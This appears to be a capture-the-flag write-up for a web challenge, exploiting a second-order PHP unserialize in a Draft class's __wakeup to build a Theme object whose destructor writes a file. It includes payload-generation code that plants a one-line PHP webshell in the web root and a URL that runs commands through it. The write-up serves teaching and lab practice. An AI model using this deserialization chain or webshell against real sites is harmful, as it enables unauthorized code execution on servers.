# Notebox Writeup

*web: medium*

## 1. Initial Recon

notebox imports note bundles: base64 of a serialised Note or Draft. the hint says after the last advisory the import path only accepts those two classes, and the operator-facing review of that change passed. the flag sits outside the web root, get code execution.

![notebox import form](screenshots/01-import-form.png)

## 2. Understanding the Import

the importer is doing:

```php
$obj = @unserialize($raw, ['allowed_classes' => ['Note', 'Draft']]);
```

so only Note and Draft can come back from the outer unserialize. but look at `Draft` — it has a `__wakeup` that does:

```php
$this->raw = @unserialize($this->raw);
```

"the snapshot is stored in the same format we serialise in". that inner unserialize has NO `allowed_classes` restriction. classic second order unserialize.

there's also a `Theme` class with `__destruct` that calls `Cache::put($this->name, $this->css)`, which writes a file to `/var/www/html/cache/<name>`. that directory is inside the web root. so if we can get a `Theme` object built during that inner unserialize, its destructor will drop a php file into the cache folder.

## 3. Building the Payload

inner object: `Theme` with name = `sh.php` and css = a small php shell.
outer object: `Draft` with raw = `serialize(inner)`.

generated with php locally:

```php
class Theme { public string $name = "sh.php"; public string $css = "<?php system(\$_GET[\"c\"]); ?>"; public string $accent = "#ffffff"; }
class Draft { public string $title = "restored draft"; public $raw = ""; }
$t = new Theme();
$d = new Draft();
$d->raw = serialize($t);
echo base64_encode(serialize($d));
```

pasted the base64 into the import box and got "Bundle accepted. Kind draft". the outer unserialize only saw Draft, then `Draft::__wakeup` unserialized the raw string and built the Theme, then at the end of the request the Theme destructor wrote `/var/www/html/cache/sh.php`.

![bundle accepted](screenshots/02-bundle-accepted.png)

## 4. Triggering the Shell

```
http://localhost:8085/cache/sh.php?c=cat /var/lib/notebox/flag
```

got:

![webshell output](screenshots/03-shell-flag.png)

```
rectf26{s3c0nd_0rd3r_un53r14l1z3_15_th3_r34l_bug}
```

the allowed_classes list on the first unserialize is useless when the object itself unserializes its own field later.
